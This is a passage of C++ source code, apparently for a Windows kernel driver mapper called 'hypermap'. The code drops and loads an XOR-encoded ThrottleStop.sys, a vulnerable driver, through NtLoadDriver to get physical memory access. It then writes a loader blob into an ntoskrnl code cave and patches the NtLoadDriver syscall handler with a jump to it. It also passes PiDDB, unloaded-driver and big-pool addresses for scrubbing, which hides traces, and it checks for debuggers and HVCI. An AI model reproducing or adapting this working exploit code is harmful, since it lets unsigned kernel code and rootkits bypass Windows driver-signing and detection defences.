        for (uint32_t x : r.ksdt_rvas) if (x == v) return;
        r.ksdt_rvas.push_back(v);
    };
    if (nb) {
        r.have_piddb = nb->piddb_lock && nb->piddb_table;
        r.piddb_lock_rva = nb->piddb_lock;
        r.piddb_table_rva = nb->piddb_table;
        r.have_unloaded = nb->unloaded != 0;
        r.unloaded_rva = nb->unloaded;
        r.have_poolbig = nb->poolbig_table && nb->poolbig_size;
        r.poolbig_table_rva = nb->poolbig_table;
        r.poolbig_size_rva = nb->poolbig_size;
        r.poolbig_stride = nb->poolbig_stride ? nb->poolbig_stride : 0x18;
        add_ksdt((uint32_t)nb->ksdt);
        for (uint32_t x : kKsdtGeneric) add_ksdt(x);
        return;
    }
    std::string how;
    uint32_t table = 0, lock = 0;
    if (scan_piddb(ntpe, &table, &lock, how)) {
        r.have_piddb = true;
        r.piddb_table_rva = table;
        r.piddb_lock_rva = lock;
        LOG("dynamic PiDDB resolve (%s): lock rva=0x%llx table rva=0x%llx",
            how.c_str(), (unsigned long long)lock, (unsigned long long)table);
    } else {
        WARN("dynamic PiDDBCacheTable/PiDDBLock resolution failed");
    }
    scan_poolbig_pairs(ntpe, r.poolbig_pairs);
    LOG("dynamic PoolBigPage candidates: %zu pair(s)", r.poolbig_pairs.size());
    r.poolbig_stride = os_build >= 22000 ? 0x20 : 0x18;
    for (uint32_t x : kKsdtGeneric) add_ksdt(x);
}

// verify resolved PiDDB globals against live memory before letting the blob lock/delete
static bool validate_piddb_runtime(pm::physmem& pm, uint64_t ntb, uint64_t ntphys,
                                   uint64_t nt_size, uint64_t lock_rva, uint64_t table_rva) {
    if (table_rva + 0x68 > nt_size || lock_rva + 0x80 > nt_size) return false;
    uint8_t tb[0x68] = {};
    if (!pm.read(ntphys + table_rva, tb, sizeof(tb))) return false;
    uint32_t ng = *(uint32_t*)(tb + 0x2C), depth = *(uint32_t*)(tb + 0x30);
    uint64_t cmp = *(uint64_t*)(tb + 0x48), alloc = *(uint64_t*)(tb + 0x50), fre = *(uint64_t*)(tb + 0x58);
    auto in_nt = [&](uint64_t p) { return p >= ntb && p < ntb + nt_size; };
    if (ng == 0 || ng > 0x10000 || depth > 0x40 || !in_nt(cmp) || !in_nt(alloc) || !in_nt(fre)) return false;
    uint64_t lk = 0;
    if (!pm.read(ntphys + lock_rva, &lk, 8)) return false;
    if (!is_kva(lk)) return false;
    return true;
}

// pick live PoolBigPageTable/Size candidates by reading their runtime values
static std::vector<std::pair<uint64_t, uint64_t>> select_poolbig_runtime(
    pm::physmem& pm, uint64_t ntb, uint64_t ntphys, uint64_t nt_size,
    const std::vector<std::pair<uint32_t, uint32_t>>& pairs) {
    std::vector<std::pair<uint64_t, uint64_t>> out;
    auto is_sz = [](uint64_t v) { return v >= 16 && v <= 0x4000000ULL && (v & (v - 1)) == 0; };
    for (const auto& pr : pairs) {
        uint32_t ra = pr.first, rb = pr.second;
        if ((uint64_t)ra + 8 > nt_size || (uint64_t)rb + 8 > nt_size) continue;
        uint64_t va = 0, vb = 0;
        if (!pm.read(ntphys + ra, &va, 8)) continue;
        if (!pm.read(ntphys + rb, &vb, 8)) continue;
        uint32_t tr = 0, sr = 0;
        if (is_kva(va) && !(va >= ntb && va < ntb + nt_size) && is_sz(vb)) { tr = ra; sr = rb; }
        else if (is_kva(vb) && !(vb >= ntb && vb < ntb + nt_size) && is_sz(va)) { tr = rb; sr = ra; }
        else continue;
        bool dup = false;
        for (const auto& e : out) if (e.first == ntb + tr) dup = true;
        if (dup) continue;
        out.push_back({ ntb + tr, ntb + sr });
        if (out.size() >= 8) break;
    }
    return out;
}

static bool start_byovd(pm::physmem& pm) {
    if (pm.open()) {
        LOG("throttlestop already loaded, reusing it");
        return true;
    }
    LOG("unpacking throttlestop -> %s", to_str(DROP_FILE).c_str());
    svc_unload(VULN_NAME);
    DeleteFileW(DROP_FILE);

    std::vector<uint8_t> drv(kThrottleStopPacked_size);
    for (size_t i = 0; i < drv.size(); i++) drv[i] = (uint8_t)(kThrottleStopPacked[i] ^ 0xA5);
    if (drv.size() < 0x200 || drv[0] != 'M' || drv[1] != 'Z') {
        ERR("embedded throttlestop decode failed (size=0x%zx %02x%02x)", drv.size(), drv[0], drv[1]);
        return false;
    }
    DBG("decoded embedded ThrottleStop.sys: %zu bytes (XOR 0xA5)", drv.size());

    HANDLE f = CreateFileW(DROP_FILE, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) {
        ERR("create %s failed err=%lu", to_str(DROP_FILE).c_str(), (unsigned long)GetLastError());
        return false;
    }
    DWORD wr = 0;
    BOOL wok = WriteFile(f, drv.data(), (DWORD)drv.size(), &wr, nullptr);
    DWORD werr = GetLastError();
    CloseHandle(f);
    if (!wok || wr != drv.size()) {
        ERR("write drop failed ok=%d written=%lu/%zu err=%lu", (int)wok, (unsigned long)wr, drv.size(), (unsigned long)werr);
        return false;
    }
    DBG("wrote %lu bytes to drop path", (unsigned long)wr);

    if (!svc_create(VULN_NAME, DROP_FILE)) {
        ERR("create service '%ls' registry key failed err=%lu", VULN_NAME, (unsigned long)GetLastError());
        return false;
    }
    DBG("service key HKLM\\SYSTEM\\CurrentControlSet\\Services\\%ls created (ImagePath=\\??\\%s)", VULN_NAME, to_str(DROP_FILE).c_str());

    NTSTATUS st = svc_load(VULN_NAME);
    LOG("NtLoadDriver(%ls) -> 0x%08X (%s)", VULN_NAME, (uint32_t)st, stat_str((uint32_t)st));
    if (st < 0) {
        ERR("couldnt load throttlestop (hvci blocklist? stale service?)");
        return false;
    }
    if (!pm.open()) {
        ERR("throttlestop loaded but open \\\\.\\ThrottleStop failed err=%lu", (unsigned long)GetLastError());
        return false;
    }
    OK("physmem ready");
    return true;
}

static void stop_byovd()
{
    LOG("---- cleanup ----");
    {
        wchar_t svc[512];
        swprintf_s(svc, 512, L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\%ls", VULN_NAME);
        UNICODE_STRING u;
        RtlInitUnicodeString(&u, svc);
        NTSTATUS st = NtUnloadDriver(&u);
        LOG("NtUnloadDriver(%ls) -> 0x%08X (%s)", VULN_NAME, (uint32_t)st, stat_str((uint32_t)st));
    }
    wchar_t key[512];
    swprintf_s(key, 512, L"SYSTEM\\CurrentControlSet\\Services\\%ls", VULN_NAME);
    LONG dr = RegDeleteTreeW(HKEY_LOCAL_MACHINE, key);
    HKEY h = nullptr;
    LONG orr = RegOpenKeyExW(HKEY_LOCAL_MACHINE, key, 0, KEY_READ, &h);
    if (orr == ERROR_SUCCESS) { RegCloseKey(h); WARN("service key still exists after delete (err=%ld)", dr); }
    else OK("service key deleted (RegDeleteTree err=%ld, verify err=%ld)", dr, orr);

    if (GetFileAttributesW(DROP_FILE) != INVALID_FILE_ATTRIBUTES) {
        BOOL dok = FALSE;
        DWORD de = 0;
        for (int attempt = 0; attempt < 6 && !dok; attempt++) {
            dok = DeleteFileW(DROP_FILE);
            de = GetLastError();
            if (!dok) Sleep(250);
        }
        if (dok) OK("drop file deleted: %s", to_str(DROP_FILE).c_str());
        else {
            BOOL sched = MoveFileExW(DROP_FILE, nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
            DWORD se = GetLastError();
            if (sched) WARN("DeleteFileW(%s) failed err=%lu (in use); scheduled delete-on-reboot", to_str(DROP_FILE).c_str(), (unsigned long)de);
            else ERR("DeleteFileW(%s) failed err=%lu; MoveFileEx delayed-delete failed err=%lu (delete it manually after reboot)",
                     to_str(DROP_FILE).c_str(), (unsigned long)de, (unsigned long)se);
        }
    } else {
        LOG("drop file already absent");
    }
    SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (scm) {
        SC_HANDLE s = OpenServiceW(scm, VULN_NAME, DELETE);
        if (s) { DeleteService(s); CloseServiceHandle(s); }
        CloseServiceHandle(scm);
    }
}

// nt base / ssdt / cave

// SystemModuleInformation works on 24H2 where EnumDeviceDrivers sometimes
// returns a bogus nt base. structs are stable x64 layouts.
struct rtl_mod_info {
    uint64_t section, mapped_base, image_base;
    uint32_t image_size, flags;
    uint16_t load_order, init_order, load_count, offset_to_name;
    uint8_t full_path[256];
};
struct rtl_mod_list { uint32_t count; rtl_mod_info mods[1]; };

static uint64_t get_nt_base() {
    HMODULE nt = GetModuleHandleW(L"ntdll.dll");
    auto qsi = (NTSTATUS (NTAPI*)(ULONG, PVOID, ULONG, PULONG))GetProcAddress(nt, "NtQuerySystemInformation");
    if (qsi) {
        ULONG need = 0;
        std::vector<uint8_t> buf(2 * 1024 * 1024);
        NTSTATUS st = qsi(11, buf.data(), (ULONG)buf.size(), &need);
        if (st == 0xC0000004 && need > buf.size()) {
            buf.resize(need + 0x1000);
            st = qsi(11, buf.data(), (ULONG)buf.size(), &need);
        }
        if (st >= 0) {
            auto* ml = (rtl_mod_list*)buf.data();
            for (uint32_t i = 0; i < ml->count && i < 4096; i++) {
                const char* p = (const char*)ml->mods[i].full_path;
                const char* base = strrchr(p, '\\');
                base = base ? base + 1 : p;
                if (strstr(base, "ntoskrnl") || strstr(base, "ntkrnlmp")) {
                    if (ml->mods[i].image_base) return (uint64_t)ml->mods[i].image_base;
                }
            }
        }
    }
    std::vector<uint64_t> bases; std::vector<std::wstring> names;
    if (!driver_list(bases, names)) return 0;
    for (size_t i = 0; i < names.size(); i++) {
        if (arg_is(names[i], L"ntoskrnl.exe")) return bases[i];
    }
    WARN("ntoskrnl.exe not in module list, using first driver base");
    return bases.empty() ? 0 : bases[0];
}

static bool get_handler(pm::physmem& pm, pefile& ntpe, uint64_t ntb, uint64_t ntphys,
                        uint32_t scno, const std::vector<uint32_t>& ksdt_rvas,
                        uint32_t* out_rva, uint64_t* out_pa) {
    const uint32_t img_sz = ntpe.size_of_image();
    auto exec_rva = [&](uint32_t rva, uint32_t* va_out, uint32_t* span_out) -> bool {
        for (int i = 0; i < ntpe.num_sections(); i++) {
            uint8_t* s = ntpe.sections() + i * 40;
            if (!(*(uint32_t*)(s + 36) & 0x20000000)) continue;
            uint32_t vsz = *(uint32_t*)(s + 8), va = *(uint32_t*)(s + 12), rsz = *(uint32_t*)(s + 16);
            uint32_t span = std::max(vsz, rsz);
            if (rva >= va && rva < va + span) {
                if (va_out) *va_out = va;
                if (span_out) *span_out = span;
                return true;
            }
        }
        return false;
    };
    // mode 0: direct nt rva (19041+). mode 1: table_va + (ent>>4), mode 2: ntbase + (ent>>4)
    auto decode = [&](uint64_t table_va, uint32_t table_rva, uint32_t idx, int mode,
                      uint32_t* hrva_out, uint64_t* hpa_out) -> bool {
        int32_t ent = pm.read<int32_t>(ntphys + table_rva + (uint64_t)idx * 4);
        if (!ent) return false;
        uint64_t hva = 0;
        if (mode == 0) hva = ntb + (uint64_t)(uint32_t)ent;
        else if (mode == 1) { if (ent <= 0) return false; hva = table_va + (uint64_t)(ent >> 4); }
        else hva = ntb + ((uint64_t)(uint32_t)ent >> 4);
        if (hva < ntb || hva >= ntb + img_sz) return false;
        uint32_t hrva = (uint32_t)(hva - ntb);
        if (!exec_rva(hrva, nullptr, nullptr)) return false;
        uint64_t hpa = ntphys + hrva;
        uint8_t code[4] = {};
        if (!pm.read(hpa, code, sizeof(code))) return false;
        if (code[0] == 0xCC || code[0] == 0x00) return false;
        if (hrva_out) *hrva_out = hrva;
        if (hpa_out) *hpa_out = hpa;
        return true;
    };
    auto try_table = [&](uint64_t table_va, uint32_t* hrva_out, uint64_t* hpa_out) -> bool {
        if (table_va < ntb || table_va >= ntb + img_sz) return false;
        uint64_t table_rva = table_va - ntb;
        if (table_va < ntb + 0x1000 && table_rva < 0x1000) return false;
        if (table_rva + (uint64_t)scno * 4 + 4 > img_sz) return false;
        // validate against the whole syscall range, not just one entry. a random
        // qword table cant make 200+ entries all land in executable sections.
        for (int mode = 0; mode < 3; mode++) {
            int bad = 0;
            for (uint32_t i = 0; i <= scno; i++) {
                if (!decode(table_va, (uint32_t)table_rva, i, mode, nullptr, nullptr)) {
                    bad++;
                    if (bad > 1) break;
                }
            }
            if (bad <= 1 && decode(table_va, (uint32_t)table_rva, scno, mode, hrva_out, hpa_out))
                return true;
        }
        return false;
    };
    auto try_ksdt_rva = [&](uint32_t rva, const char* src) -> bool {
        if ((uint64_t)rva + 8 > img_sz) return false;
        uint64_t table_va = 0;
        if (!pm.read(ntphys + rva, &table_va, 8)) return false;
        if (table_va && try_table(table_va, out_rva, out_pa)) {
            LOG("resolved KSDT via %s at rva 0x%x (service table 0x%llx)", src, rva, (unsigned long long)table_va);
            return true;
        }
        if (try_table(ntb + rva, out_rva, out_pa)) {
            LOG("resolved service table directly at rva 0x%x (%s)", rva, src);
            return true;
        }
        return false;
    };

    for (uint32_t rva : ksdt_rvas)
        if (try_ksdt_rva(rva, "known KSDT candidate")) return true;

    // fallback: scan executable sections of disk nt for `lea r10, [rip+rel]`
    // (KiSystemServiceStart and friends; target is KeServiceDescriptorTable on
    // every nt build tested: 17763/19041/22000/22621/26100/28000)
    WARN("known KSDT candidates did not validate, scanning lea r10 candidates...");
    std::vector<pefile::sec_info> secs = ntpe.section_list();
    size_t tried = 0;
    for (const auto& s : secs) {
        if (!(s.chars & 0x20000000)) continue;
        const uint8_t* d = ntpe.data + s.rp;
        for (size_t i = 0; i + 7 <= s.rsz; i++) {
            if (d[i] != 0x4C || d[i + 1] != 0x8D || d[i + 2] != 0x15) continue;
            int32_t rel = *(const int32_t*)(d + i + 3);
            int64_t cr = (int64_t)s.va + (int64_t)i + 7 + rel;
            if (cr <= 0 || cr + 8 > img_sz) continue;
            uint32_t cand_rva = (uint32_t)cr;
            if (!rva_in_nonexec_section(ntpe, cand_rva, 8)) continue;
            bool dup = false;
            for (uint32_t x : ksdt_rvas) if (x == cand_rva) dup = true;
            if (dup) continue;
            tried++;
            if (try_ksdt_rva(cand_rva, "lea r10 scan")) return true;
        }
    }
    WARN("lea r10 scan tried %zu candidates, none validated", tried);
    return false;
}

static bool get_cave(pefile& ntpe, uint32_t need, uint32_t* out_rva, uint32_t* out_size) {
    auto try_section = [&](int idx, bool use_extra) -> bool {
        uint8_t* s = ntpe.sections() + idx * 40;
        uint32_t chars = *(uint32_t*)(s + 36);
        if (!(chars & 0x20000000)) return false; // must be executable
        uint32_t vsz = *(uint32_t*)(s + 8);
        uint32_t va = *(uint32_t*)(s + 12);
        uint32_t rsz = *(uint32_t*)(s + 16);
        uint32_t start = va + ((rsz + 0xFFF) & ~0xFFFU);
        uint32_t end = va + ((vsz + 0xFFF) & ~0xFFFU);
        if (end <= start) return false;
        uint32_t pick = start + (use_extra ? 0x1000u : 0x100u);
        if (pick < start || pick >= end || end - pick < need) {
            pick = start + 0x100u;
            if (pick < start || pick >= end || end - pick < need) return false;
        }
        *out_rva = pick;
        *out_size = end - pick;
        return true;
    };
    // pad2 first, its empty exec padding
    for (int i = 0; i < ntpe.num_sections(); i++) {
        uint8_t* s = ntpe.sections() + i * 40;
        if (memcmp(s, "Pad2", 4) == 0) {
            if (try_section(i, true)) {
                LOG("code cave: section Pad2 chosen");
                return true;
            }
            WARN("Pad2 exists but has insufficient space (%u needed)", need);
        }
    }
    for (int i = 0; i < ntpe.num_sections(); i++) {
        uint8_t* s = ntpe.sections() + i * 40;
        if (memcmp(s, ".text", 5) == 0) continue;
        if (try_section(i, false)) {
            char nm[9] = {}; memcpy(nm, s, 8);
            LOG("code cave: fallback section %s chosen", nm);
            return true;
        }
    }
    return false;
}

// restore the patched prologue: write, read back, retry. returns true only when
// the original bytes are confirmed back in place.
static bool restore_handler_bytes(pm::physmem& pm, uint64_t handler_pa,
                                  const uint8_t* orig, size_t n, int attempts) {
    for (int i = 0; i < attempts; i++) {
        if (pm.write(handler_pa, orig, n)) {
            uint8_t rb[8] = {};
            if (n <= sizeof(rb) && pm.read(handler_pa, rb, n) && memcmp(rb, orig, n) == 0)
                return true;
        }
        Sleep(40);
    }
    return false;
}

static void log_nt_resolution(const nt_resolved& r) {
    LOG("nt resolve: piddb=%d (lock=0x%llx table=0x%llx) unloaded=%d (rva=0x%llx) poolbig=%d (table=0x%llx size=0x%llx stride=0x%llx) ksdt_cands=%zu",
        (int)r.have_piddb, (unsigned long long)r.piddb_lock_rva, (unsigned long long)r.piddb_table_rva,
        (int)r.have_unloaded, (unsigned long long)r.unloaded_rva,
        (int)r.have_poolbig, (unsigned long long)r.poolbig_table_rva, (unsigned long long)r.poolbig_size_rva,
        (unsigned long long)r.poolbig_stride, r.ksdt_rvas.size());
    for (size_t i = 0; i < r.ksdt_rvas.size() && i < 8; i++)
        DBG("  ksdt candidate[%zu] = rva 0x%x", i, r.ksdt_rvas[i]);
    for (size_t i = 0; i < r.poolbig_pairs.size() && i < 8; i++)
        DBG("  poolbig candidate pair[%zu] = rva 0x%x / 0x%x", i,
            r.poolbig_pairs[i].first, r.poolbig_pairs[i].second);
}

// entry

int wmain(int argc, wchar_t** argv) {
    setvbuf(stdout, nullptr, _IONBF, 0);

    {
        wchar_t exe[MAX_PATH] = {};
        GetModuleFileNameW(nullptr, exe, MAX_PATH);
        std::wstring dir = exe;
        size_t slash = dir.find_last_of(L"\\/");
        if (slash != std::wstring::npos) dir.resize(slash + 1);
        std::wstring logpath = dir + L"hypermap.log";
        _wfopen_s(&g_log, logpath.c_str(), L"w");
    }

    opts opt;
    parse_args(argc, argv, opt);

    LOG("hypermap");
    LOG("log file: %s", g_log ? "hypermap.log (next to exe)" : "(failed to open file, console only)");
    if (opt.help || opt.driver_path.empty()) {
        print_usage();
        finish(opt.help ? 0 : 1);
    }
    LOG("target driver: %s", to_str(opt.driver_path).c_str());
    LOG("options: force=%d allow_debug=%d check=%d", (int)opt.force, (int)opt.allow_debug, (int)opt.check);

    if (!elevated()) {
        if (opt.check) {
            WARN("not elevated, but --check makes no kernel changes: continuing");
        } else {
            WARN("not elevated, requesting UAC elevation...");
            if (run_elevated(argc, argv)) {
                OK("elevated instance launched");
                if (g_log) { fclose(g_log); g_log = nullptr; }
                return 0;
            }
            ERR("automatic elevation failed (UAC cancelled/denied). Right-click -> Run as administrator.");
            hint("accept the uac prompt or right click -> run as admin");
            finish(1);
        }
    } else {
        OK("elevated (administrator)");
    }
    enable_priv(L"SeDebugPrivilege");
    enable_priv(L"SeLoadDriverPrivilege");
    enable_priv(L"SeBackupPrivilege");
    enable_priv(L"SeRestorePrivilege");

    uint32_t os_build = 0;
    {
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        auto rtl_get_version = reinterpret_cast<LONG (WINAPI*)(PRTL_OSVERSIONINFOW)>(
            ntdll ? GetProcAddress(ntdll, "RtlGetVersion") : nullptr);
        RTL_OSVERSIONINFOW osv{};
        osv.dwOSVersionInfoSize = sizeof(osv);
        if (rtl_get_version && rtl_get_version(&osv) == 0) {
            os_build = (uint32_t)osv.dwBuildNumber;
            LOG("OS: Windows %lu.%lu build %lu platform %lu",
                (unsigned long)osv.dwMajorVersion, (unsigned long)osv.dwMinorVersion,
                (unsigned long)osv.dwBuildNumber, (unsigned long)osv.dwPlatformId);
        } else {
            WARN("RtlGetVersion failed");
        }
    }

    bool hvci = check_hvci();
    if (hvci) {
        WARN("hvci is on, pool code wont run");
        if (!opt.force) {
            ERR("turn off memory integrity and reboot, or --force");
            hint("turn off core isolation / memory integrity in windows security, reboot, then run again (or --force)");
            finish(1);
        }
        WARN("--force set: continuing with HVCI enabled");
    } else {
        OK("HVCI / memory integrity not enforced");
    }

    auto dbg_hits = check_debugger();
    if (dbg_hits.empty()) {
        OK("no debugger indicators found");
    } else {
        for (const auto& h : dbg_hits) WARN("debugger indicator: %s", h.c_str());
        if (!opt.allow_debug) {
            ERR("debugger found, detach it or --allow-debug");
            hint("close the debugger or pass --allow-debug");
            finish(1);
        }
        WARN("--allow-debug set: continuing despite debugger indicators");
    }

    std::vector<uint8_t> raw, staged;
    pe_image pd;
    std::string derr;
    if (!build_image(opt.driver_path, raw, staged, pd, derr)) {
        ERR("driver validation failed: %s", derr.c_str());
        hint("Drag a valid x64 kernel driver (.sys) onto hypermap.exe, or pass its full path: hypermap.exe path\\to\\driver.sys");
        finish(1);
    }
    OK("driver validated and staged (%zu byte image)", staged.size());
    if (opt.check) {
        wchar_t sysdir[MAX_PATH] = {};
        GetSystemDirectoryW(sysdir, MAX_PATH);
        std::wstring ntpath = std::wstring(sysdir) + L"\\ntoskrnl.exe";
        pefile ntpe;
        if (ntpe.load(to_str(ntpath).c_str())) {
            const nt_build* nb = find_build(ntpe.timestamp());
            LOG("nt disk image: SizeOfImage=0x%x, %u sections, TimeDateStamp=0x%08X (%s)",
                ntpe.size_of_image(), ntpe.num_sections(), ntpe.timestamp(), nb ? nb->ver : "unknown build");
            nt_resolved nr;
            resolve_nt_static(ntpe, nb, os_build, nr);
            LOG("check resolve (primary):");
            log_nt_resolution(nr);
            if (nb) {
                nt_resolved dyn;
                resolve_nt_static(ntpe, nullptr, os_build, dyn);
                LOG("check resolve (dynamic pattern scanner, for reference):");
                log_nt_resolution(dyn);
            }
            uint32_t cave_rva = 0, cave_space = 0;
            if (get_cave(ntpe, (uint32_t)kLoaderBlob_size, &cave_rva, &cave_space))
                OK("check: exec cave available: rva=0x%x space=0x%x (blob %u bytes)",
                   cave_rva, cave_space, kLoaderBlob_size);
            else
                WARN("check: no exec cave big enough for the %u byte blob", kLoaderBlob_size);
        } else {
            WARN("check: cannot load disk ntoskrnl.exe");
        }
        OK("check mode: driver parsed/staged OK; no kernel actions performed");
        finish(0);
    }

    if (!ac_precheck(opt.force)) finish(2);

    pm::physmem pm;
    bool mapped = false;
    LOADER_PARAMS lp{};
    bool handler_patched = false;
    uint8_t orig_handler[8] = {};
    uint64_t handler_pa = 0, handler_va = 0;
    uint64_t cave_pa = 0;
    bool cave_written = false;
    uint64_t ntb = 0, ntphys = 0;
    const nt_build* nb = nullptr;
    nt_resolved nres;
    pefile ntpe;

    bool success = false;
    do {
        if (!start_byovd(pm)) break;

        ntb = get_nt_base();
        if (!ntb) { ERR("failed to resolve ntoskrnl base"); break; }
        unsigned long long ram_kb = 0;
        GetPhysicallyInstalledSystemMemory(&ram_kb);
        if (!ram_kb) {
            MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
            if (GlobalMemoryStatusEx(&ms)) ram_kb = ms.ullTotalPhys / 1024ULL;
        }
        uint64_t ram_max = ram_kb * 1024ULL;
        LOG("ntoskrnl VA base = 0x%llx, installed RAM = %llu MB", (unsigned long long)ntb, ram_kb / 1024);
        ntphys = nt_phys_base(pm, ram_max);
        if (!ntphys) { ERR("couldnt find ntoskrnl in phys memory (timestamp)"); break; }
        OK("ntoskrnl PA base = 0x%llx (TimeDateStamp match)", (unsigned long long)ntphys);

        wchar_t sysdir[MAX_PATH] = {};
        GetSystemDirectoryW(sysdir, MAX_PATH);
        std::wstring ntpath = std::wstring(sysdir) + L"\\ntoskrnl.exe";
        if (!ntpe.load(to_str(ntpath).c_str())) { ERR("cannot load disk ntoskrnl.exe"); break; }
        nb = find_build(ntpe.timestamp());
        LOG("nt disk image: SizeOfImage=0x%x, %u sections, TimeDateStamp=0x%08X (%s)",
            ntpe.size_of_image(), ntpe.num_sections(), ntpe.timestamp(), nb ? nb->ver : "unknown build");
        if (!nb)
            LOG("nt build not in kBuilds - using dynamic pattern resolution for PiDDB/PoolBig globals");
        resolve_nt_static(ntpe, nb, os_build, nres);
        log_nt_resolution(nres);

        // live validation of resolved globals before anything in ring0 touches them
        uint64_t piddb_lock_va = 0, piddb_table_va = 0, unloaded_va = 0;
        if (nres.have_piddb) {
            // known kBuilds rows come from PDB symbols and are trusted; dynamic
            // resolutions are checked against live memory before ring0 uses them
            bool ok = (nb != nullptr);
            if (!ok) ok = validate_piddb_runtime(pm, ntb, ntphys, ntpe.size_of_image(),
                                                 nres.piddb_lock_rva, nres.piddb_table_rva);
            if (ok) {
                piddb_lock_va = ntb + nres.piddb_lock_rva;
                piddb_table_va = ntb + nres.piddb_table_rva;
                OK("PiDDB globals ready (lock=0x%llx table=0x%llx, %s)",
                   (unsigned long long)piddb_lock_va, (unsigned long long)piddb_table_va,
                   nb ? "known build table" : "live-validated dynamic resolve");
            } else {
                WARN("PiDDB globals failed live validation - piddb scrub skipped for safety");
            }
        }
        if (nres.have_unloaded) unloaded_va = ntb + nres.unloaded_rva;

        std::vector<std::pair<uint64_t, uint64_t>> pb_cands;
        if (nres.have_poolbig) {
            pb_cands.push_back({ ntb + nres.poolbig_table_rva, ntb + nres.poolbig_size_rva });
        } else if (!nres.poolbig_pairs.empty()) {
            pb_cands = select_poolbig_runtime(pm, ntb, ntphys, ntpe.size_of_image(), nres.poolbig_pairs);
        }
        if (pb_cands.empty())
            WARN("PoolBigPageTable globals not resolved for this nt build - big pool scrub will be skipped");
        else
            LOG("PoolBigPageTable candidates: %zu (selected table=0x%llx size=0x%llx)",
                pb_cands.size(), (unsigned long long)pb_cands[0].first, (unsigned long long)pb_cands[0].second);

        uint32_t scno = sysno("NtLoadDriver");
        if (!scno) { ERR("cannot read NtLoadDriver syscall number from ntdll"); break; }
        LOG("NtLoadDriver syscall number = %u (0x%x)", scno, scno);

        uint32_t handler_rva = 0;
        if (!get_handler(pm, ntpe, ntb, ntphys, scno, nres.ksdt_rvas, &handler_rva, &handler_pa)) {
            ERR("failed to resolve NtLoadDriver SSDT handler");
            break;
        }
        handler_va = ntb + handler_rva;
        LOG("NtLoadDriver handler: rva=0x%x va=0x%llx pa=0x%llx",
            handler_rva, (unsigned long long)handler_va, (unsigned long long)handler_pa);
        {
            uint8_t disk8[8] = {}, phys8[8] = {}, hb[16] = {};
            if (ntpe.rva_read(handler_rva, disk8, 8)) {
                if (!pm.read(handler_pa, phys8, 8) || memcmp(disk8, phys8, 8) != 0) {
                    ERR("handler bytes in physical memory do not match disk ntoskrnl (unexpected image mapping)");
                    break;
                }
            }
            pm.read(handler_pa, hb, 12);
            LOG("handler bytes: %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x %02x",
                hb[0],hb[1],hb[2],hb[3],hb[4],hb[5],hb[6],hb[7],hb[8],hb[9],hb[10],hb[11]);
        }

        uint32_t cave_rva = 0, cave_space = 0;
        if (!get_cave(ntpe, (uint32_t)kLoaderBlob_size, &cave_rva, &cave_space)) {
            ERR("no exec cave big enough for the %u byte blob", kLoaderBlob_size);
            break;
        }
        uint64_t cave_va = ntb + cave_rva;
        cave_pa = ntphys + cave_rva;
        LOG("code cave: rva=0x%x va=0x%llx pa=0x%llx space=0x%x", cave_rva,
            (unsigned long long)cave_va, (unsigned long long)cave_pa, cave_space);
        LOG("staging blob: %u bytes, entry offset +0x%x -> entry VA 0x%llx",
            kLoaderBlob_size, kLoaderEntryOff, (unsigned long long)(cave_va + kLoaderEntryOff));

        if (!pm.write(cave_pa, kLoaderBlob, kLoaderBlob_size)) { ERR("cave write failed"); break; }
        cave_written = true;
        {
            std::vector<uint8_t> rb(kLoaderBlob_size);
            if (!pm.read(cave_pa, rb.data(), rb.size()) || memcmp(rb.data(), kLoaderBlob, rb.size()) != 0) {
                ERR("cave readback mismatch");
                break;
            }
            OK("staging blob written and readback verified");
        }

        if (handler_pa & 7) { ERR("handler address 0x%llx is not 8-byte aligned - refusing to patch", (unsigned long long)handler_pa); break; }
        if (!pm.read(handler_pa, orig_handler, 8)) { ERR("handler read failed"); break; }
        {
            // 5-byte rel32 jmp + 3 NOPs fits in a single 8-byte physical write, so the
            // prologue is never left half-patched. both addresses live in nt image.
            int64_t rel = (int64_t)(cave_va + kLoaderEntryOff) - (int64_t)(handler_va + 5);
            if (rel < INT32_MIN || rel > INT32_MAX) { ERR("code cave out of rel32 range from handler"); break; }
            uint8_t patch8[8] = { 0xE9, 0, 0, 0, 0, 0x90, 0x90, 0x90 };
            int32_t rel32 = (int32_t)rel;
            memcpy(patch8 + 1, &rel32, 4);
            if (!pm.write(handler_pa, patch8, 8)) { ERR("handler patch write failed"); break; }
            handler_patched = true;
            uint8_t rb[8] = {};
            if (!pm.read(handler_pa, rb, 8) || memcmp(rb, patch8, 8) != 0) { ERR("handler patch readback mismatch"); break; }
            OK("handler patched (8-byte rel32 jmp -> staging blob)");
        }

        lp = {};
        lp.magic = LOADER_ABI_MAGIC;
        lp.user_image = (uint64_t)staged.data();
        lp.image_size = pd.image_size;
        lp.nt_base = ntb;
        lp.hal_base = 0;
        lp.entry_rva = pd.entry_rva;
        lp.piddb_lock_va = piddb_lock_va;
        lp.piddb_table_va = piddb_table_va;
        lp.unloaded_va = unloaded_va;
        lp.nt_image_size = ntpe.size_of_image();
        lp.dpc_blob_va = (uint64_t)kDpcBlob;
        lp.dpc_blob_size = kDpcBlob_size;
        lp.dpc_entry_off = kDpcEntryOff;
        lp.poolbig_table_va = pb_cands.empty() ? 0 : pb_cands[0].first;
        lp.poolbig_size_va = pb_cands.empty() ? 0 : pb_cands[0].second;
        lp.poolbig_stride = nres.poolbig_stride ? nres.poolbig_stride : 0x18;
        lp.poolbig_cand_count = 0;
        for (size_t k = 0; k < pb_cands.size() && k < 8; k++) {
            lp.poolbig_cand[k * 2] = pb_cands[k].first;
            lp.poolbig_cand[k * 2 + 1] = pb_cands[k].second;
            lp.poolbig_cand_count = k + 1;
        }
        LOG("params: image=0x%llx size=0x%x entry=0x%x dpc_blob=0x%x(+0x%x) poolbig_table=0x%llx cand=%llu stride=0x%llx",
            (unsigned long long)lp.user_image, lp.image_size, pd.entry_rva,
            kDpcBlob_size, kDpcEntryOff, (unsigned long long)lp.poolbig_table_va,
            (unsigned long long)lp.poolbig_cand_count, (unsigned long long)lp.poolbig_stride);

        typedef NTSTATUS (NTAPI* fn_nt_load_driver_t)(PUNICODE_STRING);
